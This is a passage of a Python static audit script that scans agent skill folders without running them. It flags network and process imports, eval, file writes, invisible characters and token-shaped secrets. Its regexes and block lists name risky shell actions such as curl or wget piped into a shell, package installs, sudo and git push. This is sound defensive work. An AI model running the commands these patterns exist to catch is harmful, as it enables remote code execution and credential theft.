#!/usr/bin/env python3
"""Static safety scan of one or more skill folders, or of a whole pack root. PROPOSED.

    python3 -I -B scripts/skill_audit.py PATH [PATH ...] [--verbose]
    python3 -I -B scripts/skill_audit.py --self-test

An unknown option exits 2. `--` ends the options, for a path that starts with a hyphen.

New in the cyberzro-team pack. It is not SkillSpector, it lifts no hold, and a clean result is
not a review or an approval. It reads files and prints. It never imports, runs or installs what
it scans: Python is parsed with the `ast` module, never executed. Standard library only. No
network, no subprocess. It writes only inside a temporary directory during --self-test.

One line per finding: `PASS|WARN|FAIL <check-id> <file>: <detail>`. Exit code = FAIL count,
capped at 100. A WARN never fails; it is recorded for the reviewer. PASS lines need --verbose.

The summary line counts the files scanned, the files found but not scanned (FS02), and the
folders skipped by name, with their names, and, when there are any, the folders that could not
be listed (A03). A file counts as scanned only when it was read and checked. Below a scanned
folder, a folder named `.git`, `__pycache__`, `node_modules` or `_library` is skipped: name it on
the command line to audit it.

The run itself (A00 to A03 are this script's ids, not the A ids of _tools/validate.py):
  A00 PASS  a scanned file with no finding
  A01 FAIL  a path given on the command line does not exist
  A02 FAIL  a path given on the command line under which no file was scanned: an empty folder, a
            folder that holds only folders skipped by name, symlinks, folders that could not be
            listed or files that could not be scanned (FS02), or a named file that could not be
            scanned. Nothing scanned is never a clean result, so the exit code is not 0
  A03 FAIL  a folder that could not be listed (no permission, or removed during the walk): nothing
            in it was scanned. One line per folder, and the summary counts them

Python files (abstract syntax tree, so a pattern held in a string is not a hit). Every name is first
resolved to the module it comes from, and the lists below are module-level: `import x as y`,
`from x import y as z`, `from x import *`, `__import__('x')`, `importlib.import_module('x')`,
`getattr(x, 'y')`, `sys.modules['x']`, `vars(x)['y']`, `x.__dict__['y']` and a plain assignment
(`o = os`) all resolve. A C or platform module is the module it stands behind (MODULE_CANON): `posix`
and `nt` are `os`, `_socket` is `socket`, `_posixsubprocess` and `_winapi` are `subprocess`, `_io` is `io`.
  PY00 FAIL  the file cannot be parsed, or nests too deeply to resolve, so it cannot be audited
  PY01 FAIL  import or use of a network or process module, or of the C module behind one; an asyncio
             or logging call that opens a connection or a server
  PY02 FAIL  eval, exec, compile, __import__, or a dynamic import or run call
       WARN  getattr, vars() or __dict__ on a module with a computed name
  PY03 FAIL  os.system, os.popen, an os exec, spawn or fork call (also as posix or nt), pty.spawn,
             asyncio create_subprocess_* or a loop's subprocess_exec/_shell, ProcessPoolExecutor
  PY04 FAIL  a delete call outside self-test scope
  PY05 FAIL  outside self-test scope: a file write, copy, move, mkdir, permission or metadata change;
             any opener in a write mode (open, io, codecs, gzip, bz2, lzma, tarfile `w:gz`, zipfile,
             wave, shelve.open (default `c`), dbm.open `c`/`n`/`w`); os.open with a write flag;
             os.write; sqlite3.connect (not `:memory:`, not a `mode=ro` URI); an archive's extract or
             extractall; logging.FileHandler and its relatives, also as a base class or an alias;
             logging.basicConfig(filename=); fileinput inplace; any tempfile file or folder
       WARN  the same in an allowlisted pack tool; an opener whose mode, flags or arguments cannot be
             read: not a literal, `*args`/`**kwargs`, or the opener passed by reference
  PY06 WARN  an import outside the standard library, of a module that needs a second look, or a star
             import (its names are still traced)
  PY07 WARN  self-test scope writes files but creates no tempfile directory
Shell files (FAIL) and code in markdown (WARN: fenced blocks, and inline code that reads as a
command line on a line that does not forbid it):
  SH01 content piped or substituted into a shell or interpreter
  SH02 curl or wget            SH03 package install or remote package run
  SH04 git push                SH05 sudo
  SH06 chmod that adds execute, in a script or block that also downloads
Every text file:
  TX01 FAIL  zero-width, direction-control or tag character (WARN: leading byte order mark,
             soft hyphen, variation selector)
  TX02 WARN  a long base64-like run            TX03 WARN  a URL host outside ALLOW_HOSTS
  TX04 FAIL  a private-key header              TX05 FAIL  a token-shaped string (WARN when it is
  TX06 WARN  a secret-looking assignment                  plainly a placeholder)
  MD01 WARN  SKILL.md front matter pre-approves tools   MD02 WARN  an HTML comment in markdown
  FS01 FAIL  a symlink that leaves the scanned folder (WARN when it stays inside)
  FS02 WARN  a binary, oversized or unreadable file, not scanned
       FAIL  the same for a script: a .py, .sh, .bash, .zsh or .ksh file, or any file in a folder
             named `scripts` below the scanned folder, since a script the audit did not read may
             still be run after it; and a NUL byte in a text-suffix file (the rest of that file is
             scanned with the NULs removed)
Secret values are never printed: only the pattern name, the line and the length.

Allowlisted, on purpose:
  - File operations in self-test scope. Scope is any function whose name contains `self_test`
    or `fixture`, anything used only from such a function, and an `if` that tests for the
    self-test flag, alone or as one part of an `and` (never negated, never in an `or`). The pack's self-tests build fixtures with tempfile and remove them with
    shutil.rmtree; tempfile is allowed only there. Counted in the summary; counted per file
    with --verbose.
  - KNOWN_WRITERS: two pack tools that write by design, matched by exact path and only when
    the scanned folder is a pack root. Their writes are WARN, never hidden.
  - ALLOW_HOSTS and ALLOW_URL_PREFIXES: reserved documentation domains, the standards bodies
    the pack cites, the harness vendor's documentation, and the one real SkillSpector project.
Changing any of these lists is a change to this script: it goes through skill-governance.

Limits: static only. A name built at run time (`getattr(os, name)` is a WARN, not a FAIL), a module
reached through an object the scan cannot resolve, code reached inside an allowed module, and
instructions written as plain prose in a SKILL.md are out of reach. That is why an independent
review comes after this scan.
"""
import ast
import contextlib
import io
import os
import re
import shutil
import sys
import tempfile
import unicodedata
from pathlib import Path

# _library/ holds vendored third-party text, checked by _tools/library_check.py against its lock.
# Below the scanned root it is skipped; name it on the command line to audit it.
SKIP_DIRS = {".git", "__pycache__", "node_modules", "_library"}
MAX_BYTES = 2 * 1024 * 1024
WALK = os.walk  # --self-test swaps this to stand for a folder that cannot be listed
# A file not scanned (FS02) is a FAIL, not a WARN, when it has one of these suffixes or sits in a
# folder named `scripts` below the scanned folder.
SCRIPT_SUFFIXES = {".py", ".sh", ".bash", ".zsh", ".ksh"}
# Files that must be text. A NUL in one of them is a FAIL, and the rest is still scanned.
TEXT_SUFFIXES = {".md", ".markdown", ".mdx", ".py", ".sh", ".bash", ".zsh", ".json", ".yaml", ".yml",
                 ".toml", ".txt", ".cfg", ".ini", ".csv", ".js", ".ts", ".html"}
CAP = 5  # findings printed per file per check id; the rest are counted in one line

ALLOW_HOSTS = ("example.com", "example.org", "example.net",       # reserved for documentation
               "owasp.org", "mitre.org", "nist.gov", "osv.dev",   # frameworks and advisories cited
               "agentskills.io", "claude.com", "anthropic.com")   # skill format and harness docs
ALLOW_URL_PREFIXES = (("github.com", "/nvidia/skillspector"),)    # the real project named in R12
KNOWN_WRITERS = {
    "_tools/index.py": "the index builder writes the generated index, registry and checksum files",
    "_tools/links.py": "the link checker writes a link graph only when run with --graph",
}

# ---------------------------------------------------------------- text checks

INVISIBLE = re.compile("[\u061c\u180e\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff"
                       "\U000e0000-\U000e007f\U000e0100-\U000e01ef]")
SOFT = re.compile("[\u00ad\ufe00-\ufe0f]")
B64 = (re.compile(r"[A-Za-z0-9+/]{100,}={0,2}"), re.compile(r"[A-Za-z0-9_-]{100,}"))
HEX = re.compile(r"[0-9a-fA-F]+")
URL = re.compile(r"\b(?:https?|ftp|sftp|ssh|git|wss?)://([^\s/?#\"'<>`)\]\\|,;]+)([^\s\"'<>`)\]\\|]*)", re.I)
PRIVKEY = re.compile(r"-----BEGIN (?:[A-Z0-9]+ )*PRIVATE KEY(?: BLOCK)?-----")
TOKENS = [
    ("GitHub token", re.compile(r"(?<![A-Za-z0-9_])gh[pousr]_[A-Za-z0-9]{36,}")),
    ("GitHub fine-grained token", re.compile(r"(?<![A-Za-z0-9_])github_pat_[A-Za-z0-9_]{22,}")),
    ("AWS access key id", re.compile(r"(?<![A-Z0-9])(?:AKIA|ASIA)[0-9A-Z]{16}(?![0-9A-Z])")),
    ("Slack token", re.compile(r"(?<![A-Za-z0-9])xox[abprs]-[A-Za-z0-9-]{10,}")),
    ("API key with an sk- prefix", re.compile(r"(?<![A-Za-z0-9_-])sk-[A-Za-z0-9_-]{20,}")),
    ("Google API key", re.compile(r"(?<![A-Za-z0-9_-])AIza[0-9A-Za-z_-]{35}")),
    ("JSON web token", re.compile(r"(?<![A-Za-z0-9_-])eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")),
    ("bearer credential", re.compile(r"(?i)\bauthorization:\s*bearer\s+[A-Za-z0-9._~+/-]{20,}")),
]
GENERIC = re.compile(r"(?i)\b(?:api[_-]?key|secret(?:[_-]?key)?|passwd|password|access[_-]?token|auth[_-]?token"
                     r"|client[_-]?secret)\b[\"']?\s*[:=]\s*[\"']?([A-Za-z0-9/+_=.-]{20,})")
PLACEHOLDER = re.compile(r"(?i)example|redact|placeholder|dummy|fake|sample|xxxx|changeme|your[_-]")


def line_of(text, pos):
    return text.count("\n", 0, pos) + 1


def capped(found, level, cid, more):
    """found: list of detail strings -> findings, at most CAP of them plus one count line."""
    out = [(level, cid, d) for d in found[:CAP]]
    if len(found) > CAP:
        out.append((level, cid, f"{len(found) - CAP} more: {more}"))
    return out


def host_allowed(host, path):
    if any(host == h or host.endswith("." + h) for h in ALLOW_HOSTS):
        return True
    return any(host in (h, "www." + h) and path.lower().startswith(p) for h, p in ALLOW_URL_PREFIXES)


def mixed(s):
    return any(c.isdigit() for c in s) and any(c.islower() for c in s) and any(c.isupper() for c in s)


def text_findings(text):
    out = []
    start = 1 if text.startswith("\ufeff") else 0
    if start:
        out.append(("WARN", "TX01", "line 1: byte order mark at the start of the file"))
    hits = []
    for m in INVISIBLE.finditer(text, start):
        cp = ord(m.group())
        hits.append(f"line {line_of(text, m.start())}: invisible or direction-control character U+{cp:04X} "
                    f"{unicodedata.name(m.group(), 'unnamed')}")
    out += capped(hits, "FAIL", "TX01", "invisible or direction-control characters")
    soft = [f"line {line_of(text, m.start())}: U+{ord(m.group()):04X} {unicodedata.name(m.group(), 'unnamed')}"
            for m in SOFT.finditer(text)]
    out += capped(soft, "WARN", "TX01", "soft hyphens or variation selectors")

    runs, seen = [], set()
    for rx in B64:
        for m in rx.finditer(text):
            body = m.group().rstrip("=")
            n = line_of(text, m.start())
            if HEX.fullmatch(body) or not mixed(body) or n in seen:
                continue
            seen.add(n)
            runs.append(f"line {n}: base64-like run of {len(m.group())} characters. Decode it by hand before trusting it")
    out += capped(runs, "WARN", "TX02", "base64-like runs")

    hosts = {}
    for m in URL.finditer(text):
        host = m.group(1).rsplit("@", 1)[-1].split(":")[0].lower().rstrip(".")
        if host and not host_allowed(host, m.group(2)):
            first, count = hosts.get(host, (line_of(text, m.start()), 0))
            hosts[host] = (first, count + 1)
    urls = [f"line {first}: URL to `{host}`, outside the allowlist ({count} time(s))" for host, (first, count) in sorted(hosts.items())]
    out += capped(urls, "WARN", "TX03", "hosts outside the allowlist")

    keys = [f"line {line_of(text, m.start())}: private-key header (value not shown)" for m in PRIVKEY.finditer(text)]
    out += capped(keys, "FAIL", "TX04", "private-key headers")

    real, fake = [], []
    for label, rx in TOKENS:
        for m in rx.finditer(text):
            v = m.group()
            if label.startswith("API key") and not (any(c.isdigit() for c in v) and any(c.isalpha() for c in v[3:])):
                continue
            d = f"line {line_of(text, m.start())}: token-shaped string, {label} pattern, {len(v)} characters (value not shown)"
            if PLACEHOLDER.search(v) or len(set(v)) <= 8:
                fake.append(d + ". Reads as a placeholder: confirm")
            else:
                real.append(d)
    out += capped(real, "FAIL", "TX05", "token-shaped strings")
    out += capped(fake, "WARN", "TX05", "token-shaped placeholders")

    loose = []
    for m in GENERIC.finditer(text):
        v = m.group(1)
        if any(c.isdigit() for c in v) and any(c.isalpha() for c in v) and not PLACEHOLDER.search(v):
            loose.append(f"line {line_of(text, m.start())}: secret-looking assignment, {len(v)} characters (value not shown)")
    out += capped(loose, "WARN", "TX06", "secret-looking assignments")
    return out


# ---------------------------------------------------------------- shell and markdown checks

SH = [
    ("SH01", "content piped or substituted into a shell or interpreter", re.compile(
        r"\|\s*(?:sudo\s+)?(?:env\s+)?(?:/\S*/)?(?:ba|z|da|k|c|fi)?sh\b"
        r"|\|\s*(?:sudo\s+)?(?:python[0-9.]*|perl|ruby|node)\s*(?:-\s*)?(?:$|[;&|)])"
        r"|\b(?:ba|z|da|k)?sh\s+-c\s+[\"']?\$\(\s*(?:curl|wget)\b"
        r"|\b(?:ba|z|da|k)?sh\s+<\(\s*(?:curl|wget)\b"
        r"|\b(?:eval|source)\s+[\"']?[<$]\(\s*(?:curl|wget)\b")),
    ("SH02", "curl or wget", re.compile(r"(?<![\w./-])(?:curl|wget)(?![\w.-])")),
    ("SH03", "package install or remote package run", re.compile(
        r"\b(?:pip[0-9.]*|pipx|uv(?:\s+pip)?|python[0-9.]*\s+-m\s+pip)\s+install\b"
        r"|\b(?:npm|pnpm|yarn)\s+(?:install|add|ci|i)\b|(?<![\w./-])(?:npx|uvx)\s"
        r"|\b(?:apt|apt-get|dnf|yum|brew|gem|cargo|go)\s+install\b")),
    ("SH04", "git push", re.compile(r"\bgit\s+(?:-\S+\s+)*push\b")),
    ("SH05", "sudo", re.compile(r"(?<![\w./-])sudo(?![\w.-])")),
]
CHMOD = re.compile(r"\bchmod\s+(?:-\S+\s+)*(?:[ugoa]*\+[rwx]*x[rwx]*|0?[0-7]*[1357][0-7]{0,2})(?=\s)")
DOWNLOAD = re.compile(r"(?<![\w./-])(?:curl|wget|scp|git\s+clone)(?![\w.-])")
INDIRECT = re.compile(r"\b(?:(?:ba|z|da|k)?sh\s+-c|eval|xargs)\b")
FENCE = re.compile(r"^\s{0,3}(`{3,}|~{3,})\s*([^\s`]*)")
INLINE = re.compile(r"`([^`\n]+)`")
PROHIBIT = re.compile(r"(?i)\b(?:never|do not|don't|must not|may not|not allowed|forbidden|prohibited|on hold|is blocked|hard stop)\b")
ALLOWED_TOOLS = re.compile(r"^allowed-tools:\s*(.*)$", re.M)


def split_shell(line):
    """-> (the line without its comment, the same with quoted text blanked)."""
    full, bare, quote, i = [], [], None, 0
    while i < len(line):
        ch = line[i]
        if quote is None:
            if ch == "#" and (i == 0 or line[i - 1].isspace()):
                break
            if ch == "\\" and i + 1 < len(line):
                full.append(line[i:i + 2])
                bare.append(line[i:i + 2])
                i += 2
                continue
            if ch in "\"'":
                quote = ch
            full.append(ch)
            bare.append(ch)
        elif ch == "\\" and quote == '"' and i + 1 < len(line):
            full.append(line[i:i + 2])
            bare.append("  ")
            i += 2
            continue
        else:
            if ch == quote:
                quote = None
                bare.append(ch)
            else:
                bare.append(" ")
            full.append(ch)
        i += 1
    return "".join(full), "".join(bare)


def shell_hits(lines, first_line, script):
    """-> [(check id, label, line number, True when the match is only inside a quoted string)]."""
    hits, chmods, downloads = [], [], False
    for k, raw in enumerate(lines):
        n = first_line + k
        if script:
            full, bare = split_shell(raw)
        else:
            if raw.lstrip().startswith("#"):
                continue
            full = bare = re.sub(r"^\s*\$\s+", "", raw)
        if not full.strip():
            continue
        for cid, label, rx in SH:
            if rx.search(full):
                hits.append((cid, label, n, bool(script and not rx.search(bare) and not INDIRECT.search(bare))))
        downloads = downloads or bool(DOWNLOAD.search(full))
        if CHMOD.search(full + " "):
            chmods.append(n)
    if downloads:
        hits += [("SH06", "chmod adds execute in a script or block that also downloads", n, False) for n in chmods]
    return hits


def shell_findings(text):
    out = {}
    for cid, label, n, quoted in shell_hits(text.splitlines(), 1, True):
        if quoted:
            out.setdefault(("WARN", cid), []).append(f"line {n}: {label}, inside a quoted string")
        else:
            out.setdefault(("FAIL", cid), []).append(f"line {n}: {label}. A skill script does not do this (R12)")
    res = []
    for (level, cid), found in sorted(out.items()):
        res += capped(found, level, cid, "of the same")
    return res


def markdown_findings(text, name):
    out, found, fence = [], {}, None
    block, block_start, block_lang, comments = [], 0, "", []

    def flush():
        for cid, label, n, _ in shell_hits(block, block_start, False):
            found.setdefault(cid, []).append(f"line {n}: {label}, in a fenced block ({block_lang or 'no language'}). Read it before anyone runs it")

    for n, line in enumerate(text.splitlines(), 1):
        m = FENCE.match(line)
        if fence is None:
            if m:
                fence, block, block_start, block_lang = (m.group(1)[0], len(m.group(1))), [], n + 1, m.group(2).lower()
                continue
            if "<!--" in line:
                comments.append(n)
            if PROHIBIT.search(line):
                continue  # a rule that forbids the command is not the command
            for span in INLINE.findall(line):
                span = span.replace("\\|", "|").strip()
                if len(span.split()) < 3 and not re.search(r"\||&&|;|\$\(|://", span):
                    continue  # names a command, is not a command line
                for cid, label, _, _ in shell_hits([span], n, False):
                    found.setdefault(cid, []).append(f"line {n}: {label}, in inline code that reads as a command line")
        elif m and m.group(1)[0] == fence[0] and len(m.group(1)) >= fence[1] and not m.group(2):
            flush()
            fence = None
        else:
            block.append(line)
    if fence is not None:
        flush()
    for cid in sorted(found):
        out += capped(found[cid], "WARN", cid, "of the same")
    if comments:
        out.append(("WARN", "MD02", f"line {comments[0]}: HTML comment ({len(comments)} in the file). Hidden when rendered: read each one"))
    if name == "SKILL.md" and text.startswith("---"):
        end = text.find("\n---", 3)
        m = ALLOWED_TOOLS.search(text[:end]) if end != -1 else None
        if m:
            out.append(("WARN", "MD01", f"front matter pre-approves tools: `{m.group(1).strip()[:120]}`. Check each against least agency"))
    return out


# ---------------------------------------------------------------- python checks (ast only)

# Name resolution. Every name a file uses is resolved to the module it comes from before any list below
# is consulted: `import x as y`, `from x import y as z`, `from x import *`, `__import__('x')`,
# `importlib.import_module('x')`, `getattr(x, 'y')`, `sys.modules['x']`, `vars(x)['y']`, `x.__dict__['y']`
# and a plain assignment (`o = os`) all resolve. A C or platform module is the module it stands behind,
# so `posix.system` is `os.system` and `import _socket` is an import of `socket`.
MODULE_CANON = {"posix": "os", "nt": "os", "_io": "io", "_pyio": "io", "_socket": "socket", "_ssl": "ssl",
                "_overlapped": "socket", "_posixsubprocess": "subprocess", "_winapi": "subprocess",
                "_multiprocessing": "multiprocessing", "_posixshmem": "multiprocessing", "_ctypes": "ctypes",
                "_sqlite3": "sqlite3", "_dbm": "dbm.ndbm", "_gdbm": "dbm.gnu", "_asyncio": "asyncio",
                "_pickle": "pickle", "_imp": "importlib", "_frozen_importlib": "importlib",
                "_frozen_importlib_external": "importlib"}
NET_PROC = {"socket", "ssl", "http", "ftplib", "smtplib", "requests", "subprocess", "multiprocessing", "ctypes",
            "urllib3", "httpx", "aiohttp", "telnetlib", "poplib", "imaplib", "nntplib", "xmlrpc", "socketserver",
            "pty", "paramiko", "pexpect", "cffi", "asyncore", "asynchat", "smtpd", "pipes", "ensurepip", "venv"}
NET_PROC_DOTTED = ("urllib.request", "asyncio.subprocess", "concurrent.futures.process", "wsgiref.simple_server")
NET_USE = {"asyncio.open_connection", "asyncio.start_server", "asyncio.open_unix_connection", "asyncio.start_unix_server",
           "logging.config.listen", "logging.handlers.SocketHandler", "logging.handlers.DatagramHandler",
           "logging.handlers.SysLogHandler", "logging.handlers.SMTPHandler", "logging.handlers.HTTPHandler"}
# asyncio event-loop methods, reached through a loop object that cannot be resolved by name.
PROC_ATTRS = {"subprocess_exec", "subprocess_shell"}
NET_ATTRS = {"create_connection", "create_server", "create_datagram_endpoint", "create_unix_connection",
             "create_unix_server", "connect_accepted_socket"}  # counted only in a file that imports asyncio
SECOND_LOOK = {"asyncio": "can open sockets and subprocesses", "importlib": "dynamic import",
               "runpy": "runs other code", "pickle": "loading runs code", "marshal": "loading builds code objects",
               "webbrowser": "opens an outside program"}
BAD_BUILTINS = {"eval", "exec", "compile", "__import__"}
BUILTIN_NAMES = BAD_BUILTINS | {"open", "getattr", "vars"}
IMPORT_FUNCS = {"builtins.__import__", "importlib.import_module", "importlib.__import__"}
DYNAMIC = {"importlib.import_module", "importlib.__import__", "importlib.reload", "importlib.util.spec_from_file_location",
           "importlib.util.module_from_spec", "importlib.machinery.SourceFileLoader", "runpy.run_path", "runpy.run_module",
           "code.interact", "code.InteractiveInterpreter", "code.InteractiveConsole",
           "codeop.compile_command"} | {"builtins." + b for b in BAD_BUILTINS}
BAD_OS = {"os.system", "os.popen", "os.fork", "os.forkpty", "os.startfile", "pty.spawn", "pty.fork",
          "asyncio.create_subprocess_exec", "asyncio.create_subprocess_shell", "concurrent.futures.ProcessPoolExecutor"}
BAD_OS_PREFIX = ("os.exec", "os.spawn", "os.posix_spawn")
DELETE_CALLS = {"os.remove", "os.unlink", "os.rmdir", "os.removedirs", "os.removexattr", "shutil.rmtree"}
DELETE_ATTRS = {"unlink", "rmdir"}
# Always a write, called or not: a reference (an alias, a base class, an argument) counts as a use.
WRITE_CALLS = {"os.mkdir", "os.makedirs", "os.rename", "os.renames", "os.replace", "os.symlink", "os.link", "os.truncate",
               "os.ftruncate", "os.chmod", "os.lchmod", "os.fchmod", "os.chown", "os.lchown", "os.fchown", "os.chflags",
               "os.lchflags", "os.utime", "os.mkfifo", "os.mknod", "os.setxattr", "os.posix_fallocate", "os.write",
               "os.writev", "os.pwrite", "os.pwritev", "os.sendfile", "os.copy_file_range", "os.splice",
               "shutil.copy", "shutil.copy2", "shutil.copyfile", "shutil.copytree", "shutil.move", "shutil.copymode",
               "shutil.copystat", "shutil.chown", "shutil.make_archive", "shutil.unpack_archive",
               "logging.FileHandler", "logging.handlers.RotatingFileHandler", "logging.handlers.TimedRotatingFileHandler",
               "logging.handlers.WatchedFileHandler", "zipfile.ZipFile.extract", "zipfile.ZipFile.extractall",
               "tarfile.TarFile.extract", "tarfile.TarFile.extractall", "zipapp.create_archive", "py_compile.compile",
               "compileall.compile_dir", "compileall.compile_file", "compileall.compile_path"}
WRITE_ATTRS = {"write_text", "write_bytes", "touch", "mkdir", "rename", "symlink_to", "hardlink_to", "chmod", "lchmod",
               "link_to", "copy_into", "move_into", "extractall"}
TEMP_FUNCS = {"mkdtemp", "mkstemp", "TemporaryDirectory", "NamedTemporaryFile", "TemporaryFile", "SpooledTemporaryFile"}
OS_WRITE_FLAGS = ("O_WRONLY", "O_RDWR", "O_CREAT", "O_APPEND", "O_TRUNC", "O_TMPFILE")
SELFTEST = re.compile(r"self[_-]?test|fixture", re.I)
MODE = re.compile(r"[rwaxbtU+]+")
DBM_FLAG = re.compile(r"[rwcnfsu]+")
FUNC = (ast.FunctionDef, ast.AsyncFunctionDef)
# Calls that open a file: (position of the mode argument, its keyword, its default, the letters that write).
_OPEN_SPEC = (1, "mode", "r", "wax+")
OPEN_SPECS = {n: _OPEN_SPEC for n in (
    "builtins.open", "io.open", "io.FileIO", "codecs.open", "os.fdopen", "gzip.open", "gzip.GzipFile", "bz2.open",
    "bz2.BZ2File", "lzma.open", "lzma.LZMAFile", "tarfile.open", "tarfile.TarFile", "tarfile.TarFile.open",
    "zipfile.ZipFile", "zipfile.PyZipFile", "wave.open")}
OPEN_SPECS.update({n: (1, "flag", "r", "wcn") for n in ("dbm.open", "dbm.gnu.open", "dbm.ndbm.open", "dbm.sqlite3.open")})
OPEN_SPECS.update({n: (1, "flag", "c", "wcn") for n in ("dbm.dumb.open", "shelve.open", "shelve.DbfilenameShelf")})
# Calls whose arguments decide whether they write. Passed by reference, they cannot be judged: WARN.
ARG_WRITERS = set(OPEN_SPECS) | {"os.open", "sqlite3.connect", "logging.basicConfig", "fileinput.input", "fileinput.FileInput"}
READONLY_URI = re.compile(r"[?&]mode=(?:ro|memory)(?:&|$)")


def canon(full):
    """`posix.system` -> `os.system`, `_socket.socket` -> `socket.socket`; anything else unchanged."""
    top, dot, rest = full.partition(".")
    return MODULE_CANON[top] + dot + rest if top in MODULE_CANON else full


def const_str(node):
    return node.value if isinstance(node, ast.Constant) and isinstance(node.value, str) else None


def str_pieces(node):
    """The ordered pieces of a string expression: literal text, or None for a part that is not a literal."""
    if const_str(node) is not None:
        return [node.value]
    if isinstance(node, ast.JoinedStr):
        return [const_str(v) for v in node.values]
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        return str_pieces(node.left) + str_pieces(node.right)
    return [None]


def flag_parts(node):
    """`os.O_RDONLY | os.O_CREAT` -> ['O_RDONLY', 'O_CREAT']; an int stays an int; anything else is None."""
    if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.BitOr, ast.Add)):
        return flag_parts(node.left) + flag_parts(node.right)
    if isinstance(node, ast.Attribute):
        return [node.attr]
    if isinstance(node, ast.Name):
        return [node.id]
    if isinstance(node, ast.Constant) and isinstance(node.value, int):
        return [node.value]
    return [None]


def positive_selftest(test):
    """True only for an `if` test that holds when the self-test flag is set: `"--self-test" in argv`,
    `args.self_test`, `mode == "self-test"`. A test with any negation (`not`, `not in`, `!=`, `is not`),
    an `or`, a conditional expression, or a comparison with a false constant is not self-test scope:
    `if "--self-test" not in sys.argv:` runs on every normal run. An `and` holds only when every part
    holds, so `opts == ["--self-test"] and not args` counts when one part counts on its own."""
    if isinstance(test, ast.BoolOp) and isinstance(test.op, ast.And):
        return any(positive_selftest(v) for v in test.values)
    if not SELFTEST.search(ast.dump(test)):
        return False
    for n in ast.walk(test):
        if isinstance(n, ast.UnaryOp) and isinstance(n.op, ast.Not):
            return False
        if isinstance(n, (ast.IfExp, ast.Lambda)) or (isinstance(n, ast.BoolOp) and isinstance(n.op, ast.Or)):
            return False
        if isinstance(n, ast.Compare):
            if len(n.ops) != 1 or not isinstance(n.ops[0], (ast.In, ast.Eq)):
                return False
            if any(isinstance(x, ast.Constant) and not x.value for x in [n.left] + n.comparators):
                return False  # `flag == False`, `mode == ""`: true when the flag is NOT set
    return True


def python_findings(text, path, writer_reason=None):
    """-> (findings, number of file operations allowlisted in self-test scope)."""
    try:
        tree = ast.parse(text)
    except Exception as e:  # SyntaxError, ValueError, RecursionError, MemoryError
        return [("FAIL", "PY00", f"cannot be parsed ({type(e).__name__}), so it cannot be audited")], 0
    try:
        return _python_tree_findings(tree, path, writer_reason)
    except RecursionError:
        return [("FAIL", "PY00", "nested too deeply to resolve (RecursionError), so it cannot be audited")], 0


def _python_tree_findings(tree, path, writer_reason):
    parent = {}
    for p in ast.walk(tree):
        for c in ast.iter_child_nodes(p):
            parent[c] = p

    def site(node):
        """-> (enclosing function names, inside an `if` on the self-test flag, module-level assignment targets)."""
        names, in_if, targets = [], False, None
        child, cur = node, parent.get(node)
        while cur is not None:
            if isinstance(cur, FUNC):
                names.append(cur.name)
            elif isinstance(cur, ast.If) and any(child is b for b in cur.body) and positive_selftest(cur.test):
                in_if = True  # the body of a positive self-test test; never its `else`
            elif isinstance(cur, (ast.Assign, ast.AnnAssign)) and isinstance(parent.get(cur), ast.Module):
                tg = cur.targets if isinstance(cur, ast.Assign) else [cur.target]
                targets = [t.id for t in tg if isinstance(t, ast.Name)]
            child, cur = cur, parent.get(cur)
        return names, in_if, targets

    # Self-test scope: seed names, then anything referenced only from inside the scope.
    funcs, modvars = {}, set()
    for n in ast.walk(tree):
        if isinstance(n, FUNC):
            funcs[n.name] = funcs.get(n.name, False) or isinstance(parent.get(n), ast.ClassDef)
    for n in tree.body:
        if isinstance(n, ast.Assign):
            modvars |= {t.id for t in n.targets if isinstance(t, ast.Name)}
        elif isinstance(n, ast.AnnAssign) and isinstance(n.target, ast.Name):
            modvars.add(n.target.id)
    symbols = set(funcs) | modvars
    refs = {s: [] for s in symbols}
    for n in ast.walk(tree):
        name = None
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id in symbols:
            name = n.id
        elif isinstance(n, ast.Attribute) and funcs.get(n.attr):
            name = n.attr  # a method, reached through an object
        if name:
            s = site(n)
            if name not in s[0]:  # recursion is not a caller
                refs[name].append(s)
    scope = {s for s in symbols if SELFTEST.search(s)}

    def site_in_scope(s):
        names, in_if, targets = s
        return in_if or any(x in scope for x in names) or bool(targets and not names and all(t in scope for t in targets))

    grew = True
    while grew:
        grew = False
        for s in sorted(symbols - scope):
            if refs[s] and all(site_in_scope(x) for x in refs[s]):
                scope.add(s)
                grew = True
    # A name is not proof. A function named like a fixture that normal code also calls runs on
    # normal runs, so it leaves the scope, and so does anything only it reached.
    shrank = True
    while shrank:
        shrank = False
        for s in sorted(scope):
            if any(not site_in_scope(x) for x in refs.get(s, [])):
                scope.discard(s)
                shrank = True

    def in_selftest(node):
        names, in_if, _ = site(node)
        return in_if or any(x in scope for x in names)

    out, seen = [], set()

    def add(level, cid, line, detail):
        if (cid, line, detail) not in seen:
            seen.add((cid, line, detail))
            out.append((level, cid, f"line {line}: {detail}"))

    def bad_module(full):
        c = canon(full)
        top = c.split(".")[0]
        if top in NET_PROC:
            return top
        return next((d for d in NET_PROC_DOTTED if c == d or c.startswith(d + ".")), None)

    # Imports. `reported` holds the network and process modules already reported at an import.
    aliases, modules, defined, stars, reported = {}, set(), set(funcs), [], set()
    stdlib = getattr(sys, "stdlib_module_names", None)

    def note_import(full, line, level=0):
        if level:
            return
        bad = bad_module(full)
        top, ctop = full.split(".")[0], canon(full).split(".")[0]
        if bad:
            reported.add(bad)
            label = f"`{bad}`" if top == ctop else f"`{top}`, the module behind `{bad}`"
            add("FAIL", "PY01", line, f"import of {label}, a network or process module. A skill script reads and prints")
        elif ctop in SECOND_LOOK:
            add("WARN", "PY06", line, f"import of `{top}`: {SECOND_LOOK[ctop]}")
        elif stdlib and top not in stdlib and top != "__future__":
            here = Path(path).parent
            if not ((here / f"{top}.py").is_file() or (here / top).is_dir()):
                add("WARN", "PY06", line, f"import of `{top}`, which is not in the standard library and not beside this file")

    for n in ast.walk(tree):
        if isinstance(n, ast.ClassDef):
            defined.add(n.name)
        elif isinstance(n, ast.Import):
            for a in n.names:
                if a.asname:
                    aliases[a.asname] = a.name
                    modules.add(a.asname)
                else:
                    top = a.name.split(".")[0]
                    aliases[top] = top
                    modules.add(top)
                note_import(a.name, n.lineno)
        elif isinstance(n, ast.ImportFrom):
            # A relative import keeps its leading dots, so a local `posix.py` is never read as `os`.
            base = "." * n.level + (n.module or "")
            for a in n.names:
